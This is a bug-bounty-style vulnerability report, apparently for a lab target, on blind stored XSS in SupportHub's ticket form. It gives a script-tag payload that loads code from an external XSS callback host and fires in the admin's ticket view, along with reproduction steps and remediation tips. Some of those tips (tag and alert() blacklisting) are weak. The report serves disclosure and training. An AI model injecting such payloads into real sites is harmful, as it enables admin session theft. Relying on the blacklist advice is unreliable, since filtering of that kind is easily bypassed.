## Title
Blind XSS - SupportHub Customer Support
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://supporthub.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
SupportHub's customer support ticket submission form appears to accept and store HTML/script content in user-controlled fields. A crafted external script payload was submitted through the Name, Subject, and Message fields. After the ticket was submitted, the support request was viewed in the admin panel, where the payload was processed in the admin's browser. An external XSS reporting service received callbacks, indicating that the stored payload was executed in the admin-side context.

## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1.Open the SupportHub support request form: https://supporthub.pwnedbox.site/submit.php
2.Enter the following payload into the Name, Subject, and Message fields: "><script src=https://xss.report/c/akarshit></script>
3.Fill in the required Email field and submit the support request.
4.Confirm that the request is submitted successfully and note the generated ticket ID.
5.Access the SupportHub admin panel and sign in using the lab-provided admin account.
6.Open the submitted support ticket in the admin interface.
7.Check the XSS reporting dashboard for callbacks associated with the payload.
8.Observe callbacks for the SupportHub admin ticket-view page, confirming that the stored payload was triggered when the ticket was viewed.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
Image 1:Support request form with the payload entered into the Name, Subject, and Message fields.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/929dafea-0e79-4fd8-b498-b93987662eaf" />

Image 2:Successful ticket submission and generated ticket ID.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/959df588-b61a-4ff3-81b2-a983ece74309" />

Image 3:SupportHub admin sign-in page.

<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/327a7289-0ccf-442c-9c40-6416540c7202" />

Image 4: Admin ticket view displaying the submitted request.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/fc1841da-aa36-46bf-9e64-9a96cf657e1b" />

Image 5:XSS reporting dashboard showing callbacks from SupportHub admin pages.
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/56637792-1c54-472c-8fab-dfedf14bd2c0" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
1.It allows attackers to hijack user session

2.It potentially leads to full account takeover

3.It allows to perform unauthorized actions within the vulnerable application

## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1.Filter out HTML tags like: <script>, <img>, <svg> from the Report Name field before saving anything to the database

2.Filter out JavaScript methods like: alert(), confirm(), prompt() so even if a tag slips through the method won't execute

3.If you're using PHP then use htmlspecialchars() function before rendering any user input back to the page

4.Use Cloudflare as they have so many WAF rules that almost all XSS payloads will be blocked automatically before even reaching the server
